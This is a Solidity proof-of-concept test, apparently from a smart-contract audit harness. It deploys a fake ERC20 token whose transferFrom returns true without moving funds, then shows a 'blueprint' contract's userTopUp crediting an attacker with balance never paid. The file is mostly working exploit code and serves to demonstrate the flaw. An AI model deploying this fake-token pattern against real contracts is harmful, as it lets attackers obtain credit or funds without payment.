// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

// Closest realistic variant: token whose transferFrom returns true but performs no transfer.
// SafeERC20 only checks the return value, not the actual balance change.
contract LyingToken_9015_L04_r2 {
    function totalSupply() external pure returns (uint256) { return 0; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
    function safeTransferFrom(address, address, uint256) external pure returns (bool) { return true; }
}

contract Exploit_9015_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        LyingToken_9015_L04_r2 token = new LyingToken_9015_L04_r2();
        blueprint.addPaymentAddress(address(token));

        address attacker = address(0xBEEF);
        _attacker(attacker);

        vm.prank(attacker);
        blueprint.userTopUp(address(token), 100e18);

        uint256 credited = blueprint.userTopUpMp(attacker, address(token));
        assertGt(credited, 0, "userTopUp did not credit balance");
    }
}

